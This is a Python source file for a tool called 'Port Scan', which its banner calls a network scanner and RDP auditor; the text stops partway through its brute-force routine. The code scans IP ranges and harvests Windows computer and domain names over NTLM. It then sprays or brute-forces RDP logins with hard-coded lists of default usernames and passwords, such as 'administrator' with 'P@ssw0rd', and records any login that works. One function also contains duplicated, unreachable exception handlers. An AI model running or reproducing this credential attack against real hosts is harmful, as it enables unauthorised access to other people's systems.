import os
import sys
import socket
import struct
import ipaddress
import threading
import time
import datetime
import ssl
from concurrent.futures import ThreadPoolExecutor, as_completed, wait, FIRST_COMPLETED
import hashlib
import hmac
import platform
import re


def _md4(data):
    def F(x,y,z): return (x&y)|((~x)&z)
    def G(x,y,z): return (x&y)|(x&z)|(y&z)
    def H(x,y,z): return x^y^z
    def lr(x,n): return ((x<<n)|(x>>(32-n)))&0xFFFFFFFF
    msg=bytearray(data); orig=len(data)*8; msg.append(0x80)
    while len(msg)%64!=56: msg.append(0)
    msg+=struct.pack('<Q',orig)
    A,B,C,D=0x67452301,0xEFCDAB89,0x98BADCFE,0x10325476
    for i in range(0,len(msg),64):
        X=list(struct.unpack_from('<16I',msg,i)); a,b,c,d=A,B,C,D
        for j in range(16): k=[3,7,11,19][j%4]; a=lr((a+F(b,c,d)+X[j])&0xFFFFFFFF,k); a,b,c,d=d,a,b,c
        for j,idx in enumerate([0,4,8,12,1,5,9,13,2,6,10,14,3,7,11,15]): k=[3,5,9,13][j%4]; a=lr((a+G(b,c,d)+X[idx]+0x5A827999)&0xFFFFFFFF,k); a,b,c,d=d,a,b,c
        for j,idx in enumerate([0,8,4,12,2,10,6,14,1,9,5,13,3,11,7,15]): k=[3,9,11,15][j%4]; a=lr((a+H(b,c,d)+X[idx]+0x6ED9EBA1)&0xFFFFFFFF,k); a,b,c,d=d,a,b,c
        A=(A+a)&0xFFFFFFFF; B=(B+b)&0xFFFFFFFF; C=(C+c)&0xFFFFFFFF; D=(D+d)&0xFFFFFFFF
    return struct.pack('<4I',A,B,C,D)
if platform.system() == "Windows":
    import msvcrt
else:
    import select
    import tty
    import termios




stop_event = threading.Event()


def _keyboard_listener():
    if platform.system() == "Windows":
        while not stop_event.is_set():
            if msvcrt.kbhit():
                ch = msvcrt.getch()
                if ch == b'\x04':
                    stop_event.set()
                    break
            time.sleep(0.05)
    else:
        fd = sys.stdin.fileno()
        try:
            old_settings = termios.tcgetattr(fd)
        except termios.error:
            return
        try:
            tty.setraw(fd)
            while not stop_event.is_set():
                rlist, _, _ = select.select([sys.stdin], [], [], 0.05)
                if rlist:
                    ch = sys.stdin.read(1)
                    if ch in ('\x04', '\x03', 'q', 'Q'):
                        stop_event.set()
                        break
        finally:
            termios.tcsetattr(fd, termios.TCSADRAIN, old_settings)

try:
    from rich.console import Console
    from rich.table import Table
    from rich.live import Live
    from rich.panel import Panel
    from rich.progress import Progress, BarColumn, TextColumn, TimeRemainingColumn, SpinnerColumn
    from rich.layout import Layout
    from rich.text import Text
    from rich.align import Align
    from rich.columns import Columns
    from rich import box
except ImportError:
    print("[!] 'rich' library is required. Install it with: pip install rich")
    sys.exit(1)

console = Console()


ASCII_ART = """\
  ██████╗  ██████╗ ██████╗ ████████╗    ███████╗ ██████╗ █████╗ ███╗   ██╗
  ██╔══██╗██╔═══██╗██╔══██╗╚══██╔══╝    ██╔════╝██╔════╝██╔══██╗████╗  ██║
  ██████╔╝██║   ██║██████╔╝   ██║       ███████╗██║     ███████║██╔██╗ ██║
  ██╔═══╝ ██║   ██║██╔══██╗   ██║       ╚════██║██║     ██╔══██║██║╚██╗██║
  ██║     ╚██████╔╝██║  ██║   ██║       ███████║╚██████╗██║  ██║██║ ╚████║
  ╚═╝      ╚═════╝ ╚═╝  ╚═╝   ╚═╝       ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝"""

_WALTER_WORDS = ["Made", "By", "Walter"]


def show_banner():
    console.print(Align.center(f"[bold cyan]{ASCII_ART}[/bold cyan]"))
    console.print(Align.center("[dim white]━━━ Advanced Network Scanner & RDP Auditor ━━━[/dim white]"))
    console.print()
    words = []
    colors = ["bold magenta", "bold cyan", "bold yellow"]
    with Live(console=console, refresh_per_second=6, transient=False) as live:
        for i, word in enumerate(_WALTER_WORDS):
            words.append(f"[{colors[i]}]{word}[/{colors[i]}]")
            live.update(Align.center(" ".join(words)))
            time.sleep(0.45)
    console.print()


DEFAULT_USERS = [
    "administrator", "admin", "user", "guest", "root",
    "test", "support", "operator", "service", "backup",
    "vagrant", "pi", "ubuntu", "ec2-user", "deploy",
]

DEFAULT_PASSWORDS = [
    "", "password", "123456", "1234", "12345", "123456789",
    "Password1", "Password123", "admin", "Admin123", "admin@123",
    "Admin@123", "P@ssw0rd", "P@ssword1", "Pass@123",
    "abc123", "qwerty", "letmein", "welcome", "changeme",
    "test", "root", "toor", "pass", "1q2w3e", "1q2w3e4r",
    "Aa@123456", "123qwe!@#", "Abcd1234", "Admin1234",
    "Summer2024", "Winter2024", "Company123", "Server2024",
    "raspberry", "Adm1n!", "P@ss1234", "Welcome1",
]

SPRAY_PAIRS = [
    ("administrator", ""),
    ("administrator", "administrator"),
    ("administrator", "password"),
    ("administrator", "Password1"),
    ("administrator", "Password123"),
    ("administrator", "Admin@123"),
    ("administrator", "P@ssw0rd"),
    ("administrator", "123456"),
    ("administrator", "1234"),
    ("administrator", "admin"),
    ("administrator", "Admin123"),
    ("admin", ""),
    ("admin", "admin"),
    ("admin", "admin123"),
    ("admin", "password"),
    ("admin", "Password1"),
    ("admin", "Admin@123"),
    ("admin", "123456"),
    ("guest", ""),
    ("guest", "guest"),
    ("guest", "password"),
    ("user", ""),
    ("user", "user"),
    ("user", "password"),
    ("user", "123456"),
]


def build_wordlist(users, passwords):
    return [(u, p) for u in users for p in passwords]


DEFAULT_WORDLIST = build_wordlist(DEFAULT_USERS, DEFAULT_PASSWORDS)



scan_results_lock = threading.Lock()
scan_open_ports = []
scan_stats = {"total": 0, "scanned": 0, "open": 0, "closed": 0, "filtered": 0}
rdp_results_lock = threading.Lock()
rdp_debug_lock = threading.Lock()
rdp_hits = []
rdp_stats = {"total": 0, "checked": 0, "success": 0, "failed": 0}


def load_networks(filepath):
    networks = []
    total_ips = 0
    try:
        with open(filepath, "r") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                try:
                    if "/" in line:
                        network = ipaddress.ip_network(line, strict=False)
                        networks.append(network)
                        total_ips += network.num_addresses
                    else:
                        addr = ipaddress.ip_address(line)
                        networks.append(ipaddress.ip_network(f"{addr}/32"))
                        total_ips += 1
                except ValueError:
                    pass
    except FileNotFoundError:
        console.print(f"  [bold red]✗[/bold red] File not found: {filepath}")
        return [], 0
    return networks, total_ips


def iter_ips(networks):
    for net in networks:
        if net.prefixlen == 32:
            yield str(net.network_address)
        else:
            for ip in net.hosts():
                yield str(ip)


def scan_tcp(ip, port, timeout=2):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        result = sock.connect_ex((ip, port))
        sock.close()
        if result == 0:
            return "open"
        return "closed"
    except socket.timeout:
        return "filtered"
    except OSError:
        return "closed"


def scan_udp(ip, port, timeout=3):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(timeout)
        sock.sendto(b"\x00", (ip, port))
        try:
            data, addr = sock.recvfrom(1024)
            sock.close()
            return "open"
        except socket.timeout:
            sock.close()
            return "open|filtered"
    except OSError:
        return "closed"


def scan_target(ip, port, protocol, timeout, results_file):
    if protocol == "tcp":
        status = scan_tcp(ip, port, timeout)
    else:
        status = scan_udp(ip, port, timeout)

    with scan_results_lock:
        scan_stats["scanned"] += 1
        if status == "open":
            scan_stats["open"] += 1
            info = {}
            if port == 3389 and protocol == "tcp":
                try:
                    info = get_rdp_info(ip, port, timeout=4)
                except Exception:
                    info = {}
            entry = {"ip": ip, "port": port, "status": status, "protocol": protocol, "info": info}
            scan_open_ports.append(entry)
            line = f"{ip}:{port} [{protocol.upper()}] - {status.upper()}"
            if info.get("computer"):
                line += f" | Computer: {info['computer']}"
                if info.get("domain") and info["domain"] != info["computer"]:
                    line += f" | Domain: {info['domain']}"
            with open(results_file, "a") as f:
                f.write(line + "\n")
        elif status == "closed":
            scan_stats["closed"] += 1
        else:
            scan_stats["filtered"] += 1


def build_scan_table():
    table = Table(
        title="[bold cyan]Live Scan Results[/bold cyan]",
        box=box.ROUNDED,
        border_style="cyan",
        header_style="bold white on grey23",
        show_lines=False,
        padding=(0, 1),
        expand=True,
    )
    table.add_column("IP Address",   style="white",   min_width=18)
    table.add_column("Port",         style="magenta", justify="center", min_width=8)
    table.add_column("Protocol",     style="blue",    justify="center", min_width=8)
    table.add_column("Status",       justify="center",min_width=8)
    table.add_column("Computer",     style="yellow",  min_width=18)
    table.add_column("Domain/NLA",   style="cyan",    min_width=14)

    with scan_results_lock:
        display_items = scan_open_ports[-20:]
        for item in display_items:
            status_text = Text(f"● OPEN", style="bold green")
            info = item.get("info", {})
            computer = info.get("computer", "")
            domain   = info.get("domain", "")
            nla_flag = "[green]NLA✓[/green]" if info.get("nla") else ""
            domain_txt = f"{domain} {nla_flag}".strip() if domain and domain != computer else nla_flag
            table.add_row(
                item["ip"],
                str(item["port"]),
                item["protocol"].upper(),
                status_text,
                computer or "[dim]—[/dim]",
                domain_txt or "[dim]—[/dim]",
            )
    return table


def build_stats_panel():
    with scan_results_lock:
        total = scan_stats["total"]
        scanned = scan_stats["scanned"]
        open_count = scan_stats["open"]
        closed_count = scan_stats["closed"]
        filtered_count = scan_stats["filtered"]

    pct = (scanned / total * 100) if total > 0 else 0

    stats_text = (
        f"[bold white]Progress:[/bold white] [cyan]{scanned}[/cyan]/{total} ({pct:.1f}%)\n"
        f"[bold green]● Open:[/bold green] [green]{open_count}[/green]   "
        f"[bold red]● Closed:[/bold red] [red]{closed_count}[/red]   "
        f"[bold yellow]● Filtered:[/bold yellow] [yellow]{filtered_count}[/yellow]"
    )

    return Panel(
        stats_text,
        title="[bold white]Scanner Stats[/bold white]",
        border_style="cyan",
        box=box.ROUNDED,
        padding=(1, 2),
    )


def run_port_scanner():
    global scan_open_ports, scan_stats

    scan_open_ports = []
    scan_stats = {"total": 0, "scanned": 0, "open": 0, "closed": 0, "filtered": 0}

    console.print()
    console.print(Panel(
        "[bold cyan]Port Scanner[/bold cyan]",
        border_style="cyan",
        box=box.DOUBLE,
        padding=(0, 2),
    ))
    console.print()

    filepath = console.input("  [bold cyan]➜[/bold cyan] [white]Enter targets file path (IP/CIDR):[/white] ").strip()
    if not filepath:
        console.print("  [bold red]✗[/bold red] No file specified.")
        return

    console.print("  [dim]Loading networks...[/dim]")
    networks, total_ips = load_networks(filepath)
    if not networks:
        console.print("  [bold red]✗[/bold red] No valid targets found.")
        return

    console.print(f"  [bold green]✓[/bold green] Loaded [cyan]{len(networks)}[/cyan] networks ([cyan]{total_ips:,}[/cyan] IPs)")

    port_input = console.input("  [bold cyan]➜[/bold cyan] [white]Enter port(s) (e.g. 3389 or 80,443,8080 or 1-1000):[/white] ").strip()
    ports = parse_ports(port_input)
    if not ports:
        console.print("  [bold red]✗[/bold red] Invalid port specification.")
        return

    console.print(f"  [bold green]✓[/bold green] Scanning [cyan]{len(ports)}[/cyan] port(s)")

    thread_input = console.input("  [bold cyan]➜[/bold cyan] [white]Enter threads (default 100):[/white] ").strip()
    try:
        threads = int(thread_input) if thread_input else 100
    except ValueError:
        threads = 100

    console.print(f"  [bold green]✓[/bold green] Using [cyan]{threads}[/cyan] threads")

    proto_input = console.input("  [bold cyan]➜[/bold cyan] [white]Protocol - TCP or UDP (default TCP):[/white] ").strip().lower()
    protocol = proto_input if proto_input in ("tcp", "udp") else "tcp"
    console.print(f"  [bold green]✓[/bold green] Protocol: [cyan]{protocol.upper()}[/cyan]")

    timeout = 0.5 if protocol == "tcp" else 1

    total_scans = total_ips * len(ports)
    scan_stats["total"] = total_scans

    results_file = os.path.join(os.path.dirname(os.path.abspath(__file__)), "scan_results.txt")
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(results_file, "a") as f:
        f.write(f"\n{'='*60}\n")
        f.write(f"Scan started: {timestamp}\n")
        f.write(f"Networks: {len(networks)} | IPs: {total_ips:,} | Ports: {len(ports)} | Protocol: {protocol.upper()}\n")
        f.write(f"{'='*60}\n")

    console.print()
    console.print(f"  [bold yellow]⚡[/bold yellow] Starting scan of [cyan]{total_scans:,}[/cyan] targets...  [dim](Press Ctrl+D to stop)[/dim]")
    console.print()

    stop_event.clear()
    listener = threading.Thread(target=_keyboard_listener, daemon=True)
    listener.start()

    actual_workers = min(threads, 2000)
    batch_size = min(actual_workers * 10, 20000)

    with Live(console=console, refresh_per_second=8, transient=False) as live:
        with ThreadPoolExecutor(max_workers=actual_workers) as executor:
            active_futures = set()
            ip_gen = iter_ips(networks)
            gen_exhausted = False
            _last_ui = 0.0

            while True:
                if stop_event.is_set():
                    live.stop()
                    console.print("\n  [bold yellow]⚠[/bold yellow] Scan stopped by user (Ctrl+D)")
                    executor.shutdown(wait=False, cancel_futures=True)
                    break

                while not gen_exhausted and len(active_futures) < batch_size:
                    try:
                        ip = next(ip_gen)
                        for port in ports:
                            future = executor.submit(scan_target, ip, port, protocol, timeout, results_file)
                            active_futures.add(future)
                    except StopIteration:
                        gen_exhausted = True
                        break

                if gen_exhausted and not active_futures:
                    break

                if active_futures:
                    _done, active_futures = wait(active_futures, timeout=0.1, return_when=FIRST_COMPLETED)

                now = time.monotonic()
                if now - _last_ui >= 0.125:
                    layout = Layout()
                    layout.split_column(
                        Layout(build_stats_panel(), size=6),
                        Layout(build_scan_table()),
                    )
                    live.update(layout)
                    _last_ui = now

        layout = Layout()
        layout.split_column(
            Layout(build_stats_panel(), size=6),
            Layout(build_scan_table()),
        )
        live.update(layout)

    console.print()
    console.print(Panel(
        f"[bold green]Scan Complete![/bold green]\n\n"
        f"Total: [cyan]{scan_stats['total']:,}[/cyan]  |  "
        f"Open: [green]{scan_stats['open']:,}[/green]  |  "
        f"Closed: [red]{scan_stats['closed']:,}[/red]  |  "
        f"Filtered: [yellow]{scan_stats['filtered']:,}[/yellow]\n\n"
        f"Results saved to: [white]{results_file}[/white]",
        border_style="green",
        box=box.DOUBLE,
        padding=(1, 2),
    ))


def parse_ports(port_str):
    ports = []
    try:
        parts = port_str.split(",")
        for part in parts:
            part = part.strip()
            if "-" in part:
                start, end = part.split("-", 1)
                for p in range(int(start.strip()), int(end.strip()) + 1):
                    if 1 <= p <= 65535:
                        ports.append(p)
            else:
                p = int(part)
                if 1 <= p <= 65535:
                    ports.append(p)
    except (ValueError, TypeError):
        return []
    return ports


def detect_rdp_os(ip, port=3389, timeout=10, retries=2):
    for attempt in range(retries):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((ip, port))

            x224_cr = bytearray([
                0x03, 0x00, 0x00, 0x2b,
                0x26, 0xe0, 0x00, 0x00,
                0x00, 0x00, 0x00,
                0x43, 0x6f, 0x6f, 0x6b, 0x69, 0x65, 0x3a, 0x20,
                0x6d, 0x73, 0x74, 0x73, 0x68, 0x61, 0x73, 0x68,
                0x3d, 0x74, 0x65, 0x73, 0x74,
                0x0d, 0x0a,
                0x01, 0x00, 0x08, 0x00,
                0x03, 0x00, 0x00, 0x00,
            ])

            sock.send(x224_cr)
            response = sock.recv(1024)
            sock.close()

            if len(response) < 11:
                return "Unknown"

            if response[0] == 0x03:
                if len(response) >= 19:
                    neg_type = response[11]
                    if neg_type == 0x02:
                        return "Windows"
                    elif neg_type == 0x03:
                        return "Windows (NLA)"

                raw = response.decode("latin-1", errors="ignore").lower()
                if "xrdp" in raw:
                    return "Linux (xrdp)"
                elif "freerdp" in raw:
                    return "Linux (FreeRDP)"

                return "Windows"

            raw = response.decode("latin-1", errors="ignore").lower()
            if "xrdp" in raw:
                return "Linux (xrdp)"

            return "Unknown"

        except (socket.timeout, ConnectionRefusedError, OSError):
            if attempt < retries - 1:
                time.sleep(1)
                continue
            return "Unknown"
    return "Unknown"


def _ntlm_negotiate():
    flags = (
        0x00000001 | 0x00000002 | 0x00000004 |
        0x00000200 | 0x00008000 | 0x00080000 |
        0x20000000 | 0x80000000
    )
    return (
        b"NTLMSSP\x00" + b"\x01\x00\x00\x00"
        + struct.pack("<I", flags)
        + b"\x00" * 16
    )


def _ntlmv2_response(challenge_msg, username, password):
    challenge  = challenge_msg[24:32]
    nt_hash    = _md4(password.encode("utf-16-le"))
    user_dom   = username.upper().encode("utf-16-le")
    ntv2_key   = hmac.new(nt_hash, user_dom, hashlib.md5).digest()
    client_nonce = os.urandom(8)
    blob = (b"\x01\x01\x00\x00\x00\x00\x00\x00"
            + b"\x00" * 8
            + client_nonce
            + b"\x00" * 8)
    nt_proof   = hmac.new(ntv2_key, challenge + blob, hashlib.md5).digest()
    return nt_proof + blob, ntv2_key, nt_proof


def _ntlm_authenticate(challenge_msg, username, password):
    ntlmv2_resp, _, _ = _ntlmv2_response(challenge_msg, username, password)
    lm_resp = b"\x00" * 24
    dom_u = b""
    user_u = username.encode("utf-16-le")
    ws_u = "WORKSTATION".encode("utf-16-le")
    key = b"\x00" * 16
    flags = struct.pack("<I", 0x00000001 | 0x00000200 | 0x00008000)
    base = 72
    off_lm = base
    off_nt = off_lm + len(lm_resp)
    off_dom = off_nt + len(ntlmv2_resp)
    off_user = off_dom + len(dom_u)
    off_ws = off_user + len(user_u)
    off_key = off_ws + len(ws_u)
    def f(l, o): return struct.pack("<HHI", l, l, o)
    return (
        b"NTLMSSP\x00" + b"\x03\x00\x00\x00"
        + f(len(lm_resp), off_lm) + f(len(ntlmv2_resp), off_nt)
        + f(len(dom_u), off_dom) + f(len(user_u), off_user)
        + f(len(ws_u), off_ws) + f(len(key), off_key)
        + flags
        + lm_resp + ntlmv2_resp + dom_u + user_u + ws_u + key
    )


def _asn1len(n):
    if n < 0x80: return bytes([n])
    if n < 0x100: return bytes([0x81, n])
    return b"\x82" + struct.pack(">H", n)


def _wrap_credSSP(token):
    oct_str   = b"\x04" + _asn1len(len(token)) + token
    a0_inner  = b"\xa0" + _asn1len(len(oct_str)) + oct_str
    item_seq  = b"\x30" + _asn1len(len(a0_inner)) + a0_inner
    outer_seq = b"\x30" + _asn1len(len(item_seq)) + item_seq
    a1_tag    = b"\xa1" + _asn1len(len(outer_seq)) + outer_seq
    ver       = b"\xa0\x03\x02\x01\x06"
    body      = ver + a1_tag
    return b"\x30" + _asn1len(len(body)) + body


def _get_selected_protocol(buf):
    try:
        if len(buf) >= 19 and buf[11] == 0x02:
            return struct.unpack_from("<I", buf, 15)[0]
    except Exception:
        pass
    return 0


def get_rdp_info(ip, port=3389, timeout=5):
    info = {"computer": "", "domain": "", "nla": False}
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((ip, port))
        s.send(b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00")
        buf = s.recv(1024)
        selected = _get_selected_protocol(buf)
        info["nla"] = selected in (0x02, 0x03)
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_ciphers("ALL:@SECLEVEL=0")
        tls = ctx.wrap_socket(s, server_hostname=ip)
        tls.send(_wrap_credSSP(_ntlm_negotiate()))
        buf = tls.recv(8192)
        tls.close()
        idx = buf.find(b"NTLMSSP")
        if idx < 0:
            return info
        cm = buf[idx:]
        ti_len = struct.unpack_from("<H", cm, 40)[0]
        ti_off = struct.unpack_from("<I", cm, 44)[0]
        ti = cm[ti_off:ti_off + ti_len]
        i = 0
        while i < len(ti) - 4:
            av_id  = struct.unpack_from("<H", ti, i)[0]
            av_len = struct.unpack_from("<H", ti, i + 2)[0]
            val    = ti[i + 4:i + 4 + av_len].decode("utf-16-le", errors="ignore")
            if av_id == 1: info["computer"] = val
            if av_id == 2: info["domain"]   = val
            i += 4 + av_len
            if av_id == 0: break
    except Exception:
        pass
    return info


def try_rdp_login_nla(ip, port, username, password, timeout=5):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((ip, port))
        s.send(b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00")
        buf = s.recv(1024)
        if not buf or buf[0] != 0x03:
            s.close()
            return False, "RDP_NEG_FAIL"
        selected = _get_selected_protocol(buf)
        if selected not in (0x02, 0x03):
            s.close()
            return False, "NO_NLA"
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_ciphers("ALL:@SECLEVEL=0")
        try:
            tls = ctx.wrap_socket(s, server_hostname=ip)
        except ssl.SSLError:
            return False, "TLS_ERR"
        except OSError:
            return False, "TLS_ERR"
        try:
            tls.send(_wrap_credSSP(_ntlm_negotiate()))
            buf = tls.recv(8192)
        except Exception:
            return False, "TLS_ERR"
        if b"NTLMSSP" not in buf:
            tls.close()
            return False, "NTLM_NEG_FAIL"
        idx = buf.find(b"NTLMSSP")
        challenge_msg = buf[idx:]
        try:
            tls.send(_wrap_credSSP(_ntlm_authenticate(challenge_msg, username, password)))
            buf = tls.recv(8192)
            tls.close()
        except OSError as e:
            ec = getattr(e, "errno", 0)
            if ec in (1, 104, 10054):
                return False, "WRONG_CREDS"
            return False, "NET_ERR"
        except ssl.SSLError:
            return False, "WRONG_CREDS"
        if buf and b"\xa4" in buf:
            return False, "WRONG_CREDS"
        if buf and buf[0] == 0x30 and b"\xa3" in buf and b"\xa4" not in buf:
            return True, "SUCCESS"
        if buf and buf[0] == 0x30 and b"NTLMSSP" not in buf and b"\xa4" not in buf:
            return True, "SUCCESS"
        return False, "WRONG_CREDS"
    except socket.timeout:
        return False, "TIMEOUT"
    except ConnectionRefusedError:
        return False, "CONN_REFUSED"
    except OSError:
        return False, "NET_ERR"
    except Exception:
        return False, "ERR"
        return False, "NET_ERR"
    except Exception:
        return False, "ERR"






def build_rdp_table():
    table = Table(
        title="[bold cyan]RDP Brute Force Results[/bold cyan]",
        box=box.ROUNDED,
        border_style="cyan",
        header_style="bold white on grey23",
        show_lines=False,
        padding=(0, 1),
        expand=True,
    )
    table.add_column("IP:Port",   style="white",   min_width=22)
    table.add_column("Computer",  style="yellow",  min_width=16)
    table.add_column("Username",  style="magenta", min_width=14)
    table.add_column("Password",  style="cyan",    min_width=14)
    table.add_column("OS",        style="blue",    justify="center", min_width=14)
    table.add_column("Status",    justify="center",min_width=10)

    with rdp_results_lock:
        display_items = rdp_hits[-20:]
        for item in display_items:
            status_text = Text("● HIT", style="bold green")
            table.add_row(
                f"{item['ip']}:{item['port']}",
                item.get("computer", "[dim]—[/dim]"),
                item["username"],
                item["password"] if item["password"] else "[dim](blank)[/dim]",
                item["os"],
                status_text,
            )
    return table


def build_rdp_stats_panel():
    with rdp_results_lock:
        total = rdp_stats["total"]
        checked = rdp_stats["checked"]
        success = rdp_stats["success"]
        failed = rdp_stats["failed"]

    pct = (checked / total * 100) if total > 0 else 0

    stats_text = (
        f"[bold white]Progress:[/bold white] [cyan]{checked}[/cyan]/{total} ({pct:.1f}%)\n"
        f"[bold green]● Hits:[/bold green] [green]{success}[/green]   "
        f"[bold red]● Failed:[/bold red] [red]{failed}[/red]"
    )

    return Panel(
        stats_text,
        title="[bold white]RDP Audit Stats[/bold white]",
        border_style="cyan",
        box=box.ROUNDED,
        padding=(1, 2),
    )


def brute_target(ip, port, wordlist, results_file, target_info=None):
    SKIP_STATUSES = (
        "TIMEOUT", "RDP_NEG_FAIL", "NO_NLA", "NTLM_NEG_FAIL",
        "TLS_INTERNAL_ERR", "TLS_HANDSHAKE", "TLS_ERR",
        "CONN_REFUSED", "NET_ERR", "ERR",
    )
    info = target_info or {}
    computer = info.get("computer", "")

    for username, password in wordlist:
        # if we know the computer name, also try it as username
        success, status = try_rdp_login_nla(ip, port, username, password, timeout=5)

        if success:
            os_type = detect_rdp_os(ip, port)
            with rdp_results_lock:
                rdp_stats["checked"] += 1
                rdp_stats["success"] += 1
                entry = {
                    "ip": ip, "port": port,
                    "username": username, "password": password,
                    "os": os_type, "computer": computer,
                }
                rdp_hits.append(entry)
                with open(results_file, "a") as f:
                    f.write(
                        f"{ip}:{port} | Computer: {computer} | "
                        f"{username}:{password} | OS: {os_type}\n"
                    )
            return
        if status in SKIP_STATUSES:
            with rdp_results_lock:
                rdp_stats["checked"] += 1
                rdp_stats["failed"] += 1
            return

    with rdp_results_lock:
        rdp_stats["checked"] += 1
        rdp_stats["failed"] += 1


def run_rdp_brute():
    global rdp_hits, rdp_stats

    rdp_hits = []
    rdp_stats = {"total": 0, "checked": 0, "success": 0, "failed": 0}

    console.print()
    console.print(Panel(
        "[bold cyan]RDP Brute Force Auditor[/bold cyan]",
        border_style="cyan",
        box=box.DOUBLE,
        padding=(0, 2),
    ))
    console.print()

    source = console.input(
        "  [bold cyan]➜[/bold cyan] [white]Use scan results? (y/n, default y):[/white] "
    ).strip().lower()

    targets = []
    if source != "n":
        results_file = os.path.join(os.path.dirname(os.path.abspath(__file__)), "scan_results.txt")
        if os.path.exists(results_file):
            with open(results_file, "r") as f:
                for line in f:
                    line = line.strip()
                    if "OPEN" in line.upper() and ":" in line.split()[0] if line.split() else False:
                        try:
                            addr_part = line.split()[0]
                            ip, port = addr_part.rsplit(":", 1)
                            targets.append((ip, int(port)))
                        except (ValueError, IndexError):
                            pass
            if not targets:
                with open(results_file, "r") as f:
                    for line in f:
                        line = line.strip()
                        if ":" in line and not line.startswith("=") and not line.startswith("Scan") and not line.startswith("Target"):
                            try:
                                parts = line.split()
                                if parts:
                                    addr_part = parts[0]
                                    ip, port = addr_part.rsplit(":", 1)
                                    port = int(port)
                                    if 1 <= port <= 65535:
                                        targets.append((ip, port))
                            except (ValueError, IndexError):
                                pass
        if not targets:
            console.print("  [bold yellow]![/bold yellow] No results from scan. Enter file manually.")
            source = "n"

    if source == "n":
        filepath = console.input(
            "  [bold cyan]➜[/bold cyan] [white]Enter file with IP:PORT pairs:[/white] "
        ).strip()
        if not filepath or not os.path.exists(filepath):
            console.print("  [bold red]✗[/bold red] File not found.")
            return
        with open(filepath, "r") as f:
            for line in f:
                line = line.strip()
                if ":" in line:
                    try:
                        ip, port = line.rsplit(":", 1)
                        targets.append((ip.strip(), int(port.strip())))
                    except ValueError:
                        pass

    if not targets:
        console.print("  [bold red]✗[/bold red] No valid targets found.")
        return

    console.print(f"  [bold green]✓[/bold green] Loaded [cyan]{len(targets)}[/cyan] targets for RDP audit")

    thread_input = console.input("  [bold cyan]➜[/bold cyan] [white]Enter threads (default 100):[/white] ").strip()
    try:
        threads = int(thread_input) if thread_input else 100
    except ValueError:
        threads = 100

    console.print()
    use_files = console.input("  [bold cyan]➜[/bold cyan] [white]Use custom wordlist files? (y/n, default n):[/white] ").strip().lower()

    active_users = DEFAULT_USERS
    active_passwords = DEFAULT_PASSWORDS

    if use_files == "y":
        user_file = console.input("  [bold cyan]➜[/bold cyan] [white]Path to usernames file (one per line):[/white] ").strip()
        pass_file = console.input("  [bold cyan]➜[/bold cyan] [white]Path to passwords file (one per line):[/white] ").strip()
        if user_file and os.path.exists(user_file):
            with open(user_file, "r", encoding="utf-8", errors="ignore") as f:
                active_users = [l.strip() for l in f if l.strip()]
            console.print(f"  [bold green]✓[/bold green] Users loaded: [cyan]{len(active_users)}[/cyan] from file")
        else:
            console.print("  [bold yellow]![/bold yellow] User file not found, using defaults")
        if pass_file and os.path.exists(pass_file):
            with open(pass_file, "r", encoding="utf-8", errors="ignore") as f:
                active_passwords = [l.strip() for l in f if l.strip()]
            console.print(f"  [bold green]✓[/bold green] Passwords loaded: [cyan]{len(active_passwords)}[/cyan] from file")
        else:
            console.print("  [bold yellow]![/bold yellow] Password file not found, using defaults")
    else:
        console.print(f"  [bold green]✓[/bold green] Using built-in lists")

    active_wordlist = build_wordlist(active_users, active_passwords)
    console.print()
    spray_input = console.input(
        "  [bold cyan]➜[/bold cyan] [white]Mode: (s)pray top pairs only / (f)ull wordlist (default s):[/white] "
    ).strip().lower()
    spray_mode = spray_input != "f"

    if spray_mode:
        active_wordlist = SPRAY_PAIRS
    else:
        active_wordlist = build_wordlist(active_users, active_passwords)

    console.print(f"  [bold green]✓[/bold green] Mode: [cyan]{'Spray' if spray_mode else 'Full'}[/cyan]  |  "
                  f"Threads: [cyan]{threads}[/cyan]  |  Pairs: [cyan]{len(active_wordlist)}[/cyan]")

    # --- collect NTLM info (computer names) for all targets before bruting ---
    console.print()
    console.print(f"  [bold yellow]⟳[/bold yellow] Grabbing NTLM info from [cyan]{len(targets)}[/cyan] targets...")
    target_infos = {}
    info_lock = threading.Lock()

    def _grab_info(ip_port):
        ip, port = ip_port
        info = get_rdp_info(ip, port, timeout=4)
        with info_lock:
            target_infos[(ip, port)] = info

    actual_workers = min(threads, 2000)
    with ThreadPoolExecutor(max_workers=actual_workers) as ex:
        list(ex.map(_grab_info, targets))

    # display what we found
    info_table = Table(box=box.SIMPLE, border_style="dim", show_header=True,
                       header_style="bold white", padding=(0,1), expand=True)
    info_table.add_column("Target",   style="white",  min_width=22)
    info_table.add_column("Computer", style="yellow", min_width=18)
    info_table.add_column("Domain",   style="cyan",   min_width=14)
    info_table.add_column("NLA",      style="green",  justify="center", min_width=5)
    shown = 0
    for (ip, port), info in target_infos.items():
        if info.get("computer"):
            info_table.add_row(
                f"{ip}:{port}",
                info["computer"],
                info.get("domain", ""),
                "✓" if info.get("nla") else "✗",
            )
            shown += 1
        if shown >= 20: break
    if shown:
        console.print(Panel(info_table, title="[bold cyan]NTLM Target Intel[/bold cyan]",
                            border_style="cyan", box=box.ROUNDED, padding=(0,1)))

    # build per-target wordlists injecting computer name as username
    def _build_target_wordlist(ip, port):
        info = target_infos.get((ip, port), {})
        comp = info.get("computer", "").strip()
        base = list(active_wordlist)
        if comp:
            name = comp.lower()
